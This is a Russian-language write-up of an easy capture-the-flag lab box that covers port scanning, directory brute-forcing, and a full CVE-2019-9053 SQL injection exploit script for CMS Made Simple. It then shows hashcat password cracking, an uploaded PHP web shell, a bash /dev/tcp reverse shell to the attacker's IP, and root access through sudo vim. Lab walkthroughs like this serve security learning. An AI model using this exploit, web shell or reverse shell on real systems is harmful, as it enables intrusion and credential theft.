Сложность - лёгкая.

Найти: User.txt, Root.txt

Решение:
1.Сканируем порты жертвы:
```bash
└─$ nmap -sS -sC -sV -p- -v 10.113.132.212        
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-20 15:57 -0400
NSE: Loaded 158 scripts for scanning.
NSE: Script Pre-scanning.
Initiating NSE at 15:57
Completed NSE at 15:57, 0.00s elapsed
Initiating NSE at 15:57
Completed NSE at 15:57, 0.00s elapsed
Initiating NSE at 15:57
Completed NSE at 15:57, 0.00s elapsed
Initiating Ping Scan at 15:57
Scanning 10.113.132.212 [4 ports]
Completed Ping Scan at 15:57, 0.09s elapsed (1 total hosts)
Initiating Parallel DNS resolution of 1 host. at 15:57
Completed Parallel DNS resolution of 1 host. at 15:57, 0.50s elapsed
Initiating SYN Stealth Scan at 15:57
Scanning 10.113.132.212 [65535 ports]
Discovered open port 21/tcp on 10.113.132.212
sendto in send_ip_packet_sd: sendto(5, packet, 44, 0, 10.113.132.212, 16) => Operation not permitted
Offending packet: TCP 192.168.135.177:53723 > 10.113.132.212:53 S ttl=57 id=28360 iplen=44  seq=4059176181 win=1024 <mss 1460>
Discovered open port 80/tcp on 10.113.132.212
sendto in send_ip_packet_sd: sendto(5, packet, 44, 0, 10.113.132.212, 16) => Operation not permitted
Offending packet: TCP 192.168.135.177:53725 > 10.113.132.212:53 S ttl=52 id=53521 iplen=44  seq=4059045111 win=1024 <mss 1460>
Discovered open port 2222/tcp on 10.113.132.212
Completed SYN Stealth Scan at 16:00, 179.51s elapsed (65535 total ports)
Initiating Service scan at 16:00
Scanning 3 services on 10.113.132.212
Completed Service scan at 16:00, 6.12s elapsed (3 services on 1 host)
NSE: Script scanning 10.113.132.212.
Initiating NSE at 16:00
NSE: [ftp-bounce] PORT response: 500 Illegal PORT command.
Stats: 0:03:16 elapsed; 0 hosts completed (1 up), 1 undergoing Script Scan
NSE: Active NSE Script Threads: 1 (1 waiting)
NSE Timing: About 99.77% done; ETC: 16:00 (0:00:00 remaining)
Stats: 0:03:21 elapsed; 0 hosts completed (1 up), 1 undergoing Script Scan
NSE: Active NSE Script Threads: 1 (1 waiting)
NSE Timing: About 99.77% done; ETC: 16:00 (0:00:00 remaining)
Stats: 0:03:31 elapsed; 0 hosts completed (1 up), 1 undergoing Script Scan
NSE: Active NSE Script Threads: 1 (1 waiting)
NSE Timing: About 99.77% done; ETC: 16:00 (0:00:00 remaining)
Completed NSE at 16:00, 30.46s elapsed
Initiating NSE at 16:00
Completed NSE at 16:00, 0.71s elapsed
Initiating NSE at 16:00
Completed NSE at 16:00, 0.00s elapsed
Nmap scan report for 10.113.132.212
Host is up (0.049s latency).
Not shown: 65532 filtered tcp ports (no-response)
PORT     STATE SERVICE VERSION
21/tcp   open  ftp     vsftpd 3.0.3
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_Can't get directory listing: TIMEOUT
| ftp-syst: 
|   STAT: 
| FTP server status:
|      Connected to ::ffff:192.168.135.177
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 3
|      vsFTPd 3.0.3 - secure, fast, stable
|_End of status
80/tcp   open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-title: Apache2 Ubuntu Default Page: It works
|_http-server-header: Apache/2.4.18 (Ubuntu)
| http-robots.txt: 2 disallowed entries 
|_/ /openemr-5_0_1_3 
| http-methods: 
|_  Supported Methods: OPTIONS GET HEAD POST
2222/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.8 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 29:42:69:14:9e:ca:d9:17:98:8c:27:72:3a:cd:a9:23 (RSA)
|   256 9b:d1:65:07:51:08:00:61:98:de:95:ed:3a:e3:81:1c (ECDSA)
|_  256 12:65:1b:61:cf:4d:e5:75:fe:f4:e8:d4:6e:10:2a:f6 (ED25519)
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

NSE: Script Post-scanning.
Initiating NSE at 16:00
Completed NSE at 16:00, 0.00s elapsed
Initiating NSE at 16:00
Completed NSE at 16:00, 0.00s elapsed
Initiating NSE at 16:00
Completed NSE at 16:00, 0.00s elapsed
Read data files from: /usr/share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 217.79 seconds
           Raw packets sent: 131203 (5.773MB) | Rcvd: 2709 (620.436KB)
```
Зайдём на http версию системы:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/5c95a242-de7d-4638-b235-bc7ab0b22b7c" />
Это дефолтная страница Ubuntu

2.Брутим директории http:
```bash
└─$ feroxbuster -u http://10.113.132.212
                                                                                                                                                 
 ___  ___  __   __     __      __         __   ___
|__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
|    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
by Ben "epi" Risher 🤓                 ver: 2.13.1
───────────────────────────┬──────────────────────
 🎯  Target Url            │ http://10.113.132.212/
 🚩  In-Scope Url          │ 10.113.132.212
 🚀  Threads               │ 50
 📖  Wordlist              │ /usr/share/feroxbuster/raft-medium-directories.txt
 👌  Status Codes          │ All Status Codes!
 💥  Timeout (secs)        │ 7
 🦡  User-Agent            │ feroxbuster/2.13.1
 💉  Config File           │ /etc/feroxbuster/ferox-config.toml
 🔎  Extract Links         │ true
 🏁  HTTP methods          │ [GET]
 🔃  Recursion Depth       │ 4
───────────────────────────┴──────────────────────
 🏁  Press [ENTER] to use the Scan Management Menu™
──────────────────────────────────────────────────
404      GET        9l       32w        -c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
403      GET       11l       32w        -c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
...
301      GET        9l       28w      317c http://10.113.132.212/simple => http://10.113.132.212/simple/
...
301      GET        9l       28w      323c http://10.113.132.212/simple/admin => http://10.113.132.212/simple/admin/
...
```
Нашли интересные директории:

http://10.113.132.212/simple/:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/4b0baad3-37d4-4c64-aae1-a84f3b6bce04" />
http://10.113.132.212/simple/admin/:
Там доступ по логину и паролю системы CMS made simple

2.Зайдём на страницу разработчика http://10.113.132.212/simple/ => там мы находим версию этой веб системы - ```CMS Made Simple version 2.2.8```

3.Ищем эксплоит на эту версию в открытых источниках. Находим CVE-2019-9053. Находим гитхаб с выставленной эксплуатацией скрипта на эту уязвимость:
```python
#!/usr/bin/env python2
# Exploit Title: Unauthenticated SQL Injection on CMS Made Simple <= 2.2.9
# Date: 30-03-2019
# Exploit Author: Daniele Scanu @ Certimeter Group
# Vendor Homepage: https://www.cmsmadesimple.org/
# Software Link: https://www.cmsmadesimple.org/downloads/cmsms/
# Version: <= 2.2.9
# Tested on: Ubuntu 18.04 LTS
# CVE : CVE-2019-9053

import requests
from termcolor import colored
import time
from termcolor import cprint
import optparse
import hashlib

parser = optparse.OptionParser()
parser.add_option('-u', '--url', action="store", dest="url", help="Base target uri (ex. http://10.10.10.100/cms)")
parser.add_option('-w', '--wordlist', action="store", dest="wordlist", help="Wordlist for crack admin password")
parser.add_option('-c', '--crack', action="store_true", dest="cracking", help="Crack password with wordlist", default=False)

options, args = parser.parse_args()
if not options.url:
    print "[+] Specify an url target"
    print "[+] Example usage (no cracking password): exploit.py -u http://target-uri"
    print "[+] Example usage (with cracking password): exploit.py -u http://target-uri --crack -w /path-wordlist"
    print "[+] Setup the variable TIME with an appropriate time, because this sql injection is a time based."
    exit()

url_vuln = options.url + '/moduleinterface.php?mact=News,m1_,default,0'
session = requests.Session()
dictionary = '1234567890qwertyuiopasdfghjklzxcvbnmQWERTYUIOPASDFGHJKLZXCVBNM@._-$'
flag = True
password = ""
temp_password = ""
TIME = 1
db_name = ""
output = ""
email = ""

salt = ''
wordlist = ""
if options.wordlist:
    wordlist += options.wordlist

def crack_password():
    global password
    global output
    global wordlist
    global salt
    dict = open(wordlist)
    for line in dict.readlines():
        line = line.replace("\n", "")
        beautify_print_try(line)
        if hashlib.md5(str(salt) + line).hexdigest() == password:
            output += "\n[+] Password cracked: " + line
            break
    dict.close()

def beautify_print_try(value):
    global output
    print "\033c"
    cprint(output,'green', attrs=['bold'])
    cprint('[*] Try: ' + value, 'red', attrs=['bold'])

def beautify_print():
    global output
    print "\033c"
    cprint(output,'green', attrs=['bold'])

def dump_salt():
    global flag
    global salt
    global output
    ord_salt = ""
    ord_salt_temp = ""
    while flag:
        flag = False
        for i in range(0, len(dictionary)):
            temp_salt = salt + dictionary[i]
            ord_salt_temp = ord_salt + hex(ord(dictionary[i]))[2:]
            beautify_print_try(temp_salt)
            payload = "a,b,1,5))+and+(select+sleep(" + str(TIME) + ")+from+cms_siteprefs+where+sitepref_value+like+0x" + ord_salt_temp + "25+and+sitepref_name+like+0x736974656d61736b)+--+"
            url = url_vuln + "&m1_idlist=" + payload
            start_time = time.time()
            r = session.get(url)
            elapsed_time = time.time() - start_time
            if elapsed_time >= TIME:
                flag = True
                break
        if flag:
            salt = temp_salt
            ord_salt = ord_salt_temp
    flag = True
    output += '\n[+] Salt for password found: ' + salt

def dump_password():
    global flag
    global password
    global output
    ord_password = ""
    ord_password_temp = ""
    while flag:
        flag = False
        for i in range(0, len(dictionary)):
            temp_password = password + dictionary[i]
            ord_password_temp = ord_password + hex(ord(dictionary[i]))[2:]
            beautify_print_try(temp_password)
            payload = "a,b,1,5))+and+(select+sleep(" + str(TIME) + ")+from+cms_users"
            payload += "+where+password+like+0x" + ord_password_temp + "25+and+user_id+like+0x31)+--+"
            url = url_vuln + "&m1_idlist=" + payload
            start_time = time.time()
            r = session.get(url)
            elapsed_time = time.time() - start_time
            if elapsed_time >= TIME:
                flag = True
                break
        if flag:
            password = temp_password
            ord_password = ord_password_temp
    flag = True
    output += '\n[+] Password found: ' + password

def dump_username():
    global flag
    global db_name
    global output
    ord_db_name = ""
    ord_db_name_temp = ""
    while flag:
        flag = False
        for i in range(0, len(dictionary)):
            temp_db_name = db_name + dictionary[i]
            ord_db_name_temp = ord_db_name + hex(ord(dictionary[i]))[2:]
            beautify_print_try(temp_db_name)
            payload = "a,b,1,5))+and+(select+sleep(" + str(TIME) + ")+from+cms_users+where+username+like+0x" + ord_db_name_temp + "25+and+user_id+like+0x31)+--+"
            url = url_vuln + "&m1_idlist=" + payload
            start_time = time.time()
            r = session.get(url)
            elapsed_time = time.time() - start_time
            if elapsed_time >= TIME:
                flag = True
                break
        if flag:
            db_name = temp_db_name
            ord_db_name = ord_db_name_temp
    output += '\n[+] Username found: ' + db_name
    flag = True

def dump_email():
    global flag
    global email
    global output
    ord_email = ""
    ord_email_temp = ""
    while flag:
        flag = False
        for i in range(0, len(dictionary)):
            temp_email = email + dictionary[i]
            ord_email_temp = ord_email + hex(ord(dictionary[i]))[2:]
            beautify_print_try(temp_email)
            payload = "a,b,1,5))+and+(select+sleep(" + str(TIME) + ")+from+cms_users+where+email+like+0x" + ord_email_temp + "25+and+user_id+like+0x31)+--+"
            url = url_vuln + "&m1_idlist=" + payload
            start_time = time.time()
            r = session.get(url)
            elapsed_time = time.time() - start_time
            if elapsed_time >= TIME:
                flag = True
                break
        if flag:
            email = temp_email
            ord_email = ord_email_temp
    output += '\n[+] Email found: ' + email
    flag = True

dump_salt()
dump_username()
dump_email()
dump_password()

if options.cracking:
    print colored("[*] Now try to crack password")
    crack_password()

beautify_print()
```
Скачиваем себе на систему, доустанавливаем себе нужные зависимости и запускаем командой:
```bash
└─$ python3 poc.py -u http://10.113.132.212/simple/
```
Под конец работы эксплоита получаем такой вывод:
```bash
...
[+] Salt for password found: 1dac0d92e9fa6bb2
[+] Username found: mitch
[+] Email found: admin@admin.com
[+] Password found: 0c01f4468bd75d7a84c7eb73846e8d96
```

4.Находим пароль по хэшу и соли:
```bash
└─$ echo '0c01f4468bd75d7a84c7eb73846e8d96:1dac0d92e9fa6bb2' > hash.txt
                                                                                                                                                             
└─$ hashcat -m 20 -a 0 hash.txt /usr/share/wordlists/rockyou.txt       
hashcat (v7.1.2) starting

OpenCL API (OpenCL 3.0 PoCL 7.1+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 21.1.8, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]
====================================================================================================================================================
* Device #01: cpu-penryn-12th Gen Intel(R) Core(TM) i5-12450H, 2222/4444 MB (2222 MB allocatable), 4MCU

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 256
Minimum salt length supported by kernel: 0
Maximum salt length supported by kernel: 256

Hashes: 1 digests; 1 unique digests, 1 unique salts
Bitmaps: 16 bits, 65536 entries, 0x0000ffff mask, 262144 bytes, 5/13 rotates
Rules: 1

Optimizers applied:
* Zero-Byte
* Early-Skip
* Not-Iterated
* Single-Hash
* Single-Salt
* Raw-Hash
* Register-Limit

ATTENTION! Pure (unoptimized) backend kernels selected.
Pure kernels can crack longer passwords, but drastically reduce performance.
If you want to switch to optimized kernels, append -O to your commandline.
See the above message to find out about the exact limits.

Watchdog: Temperature abort trigger set to 90c

Host memory allocated for this attack: 513 MB (2263 MB free)

Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344385
* Bytes.....: 139921507
* Keyspace..: 14344385

0c01f4468bd75d7a84c7eb73846e8d96:1dac0d92e9fa6bb2:secret  
                                                          
Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 20 (md5($salt.$pass))
Hash.Target......: 0c01f4468bd75d7a84c7eb73846e8d96:1dac0d92e9fa6bb2
Time.Started.....: Sun Sep 20 16:30:09 2026 (0 secs)
Time.Estimated...: Sun Sep 20 16:30:09 2026 (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-256 bytes)
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........:  1804.9 kH/s (0.33ms) @ Accel:1024 Loops:1 Thr:1 Vec:4
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 4096/14344385 (0.03%)
Rejected.........: 0/4096 (0.00%)
Restore.Point....: 0/14344385 (0.00%)
Restore.Sub.#01..: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#01...: 123456 -> oooooo
Hardware.Mon.#01.: Util: 23%

Started: Sun Sep 20 16:29:59 2026
Stopped: Sun Sep 20 16:30:11 2026
```

5.<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/11f98394-18c0-4cd4-b311-ab066063d0fc" />
Заходим в систему под mitch:secret и заходим в Content -> File Manager. Добавляем туда файл ```shell.phtml``` с данными:
```php
<?php system($_GET['c']); ?>
```
Теперь, после загрузки файла пробуем зайти на ```http://10.113.132.212/simple/uploads/shell.phtml?c=id``` => должно показать id www-data. Теперь напишем реверс шелл для этой системы, предварительно слушая порт на нашей атакующей системе:
```bash
nc -lvnp 9001
```
```http://10.113.132.212/simple/uploads/shell.phtml?c=bash%20-c%20%27bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F192.168.135.177%2F9001%200%3E%261%27```
И получаем наш шелл:
```bash
└─$ nc -lvnp 9001          
listening on [any] 9001 ...
connect to [192.168.135.177] from (UNKNOWN) [10.113.132.212] 43196
bash: cannot set terminal process group (1143): Inappropriate ioctl for device
bash: no job control in this shell
www-data@Machine:/var/www/html/simple/uploads$ ls
ls
NCleanBlue
images
index.html
ngrey
shell.phtml
simplex
```
Прописываем tty, так как система ругается при использовании sudo без него:
```bash
www-data@Machine:/home$ which python3
which python3
www-data@Machine:/home$ python3 -c "import pty; pty.spawn('/bin/bash')"
python3 -c "import pty; pty.spawn('/bin/bash')"
```
Теперь заходим в /home, видим что там 2 пользователя: наш mitch и sunbath. Переключимся на mitch, зная пароль - secret:
```bash
www-data@Machine:/home$ su - mitch
su - mitch
Password: secret
mitch@Machine:~$ ls
ls
user.txt
mitch@Machine:~$ cat user
cat user.txt 
G00d j0b, keep up!
```
Первый флаг есть

5.Посмотрим, что мы можем использовать для эскалации привелегий:
```bash
mitch@Machine:~$ sudo -l
sudo -l
User mitch may run the following commands on Machine:
    (root) NOPASSWD: /usr/bin/vim
```
Отлично, нам доступен ```vim```

С помощью открытых источников/ии ищем нужную команду для эксплуатации:
```bash
mitch@Machine:/home$ sudo /usr/bin/vim -c ':!/bin/sh'
sudo /usr/bin/vim -c ':!/bin/sh'

E558: Terminal entry not found in terminfo
'unknown' not known. Available builtin terminals are:
    builtin_amiga
    builtin_beos-ansi
    builtin_ansi
    builtin_pcansi
    builtin_win32
    builtin_vt320
    builtin_vt52
    builtin_xterm
    builtin_iris-ansi
    builtin_debug
    builtin_dumb
defaulting to 'ansi'
:!/bin/sh
# id
id
uid=0(root) gid=0(root) groups=0(root)
# cd /root
cd /root
# ls
ls
root.txt
# cat root.txt
W3ll d0n3. You made it!
```
Второй флаг найден)
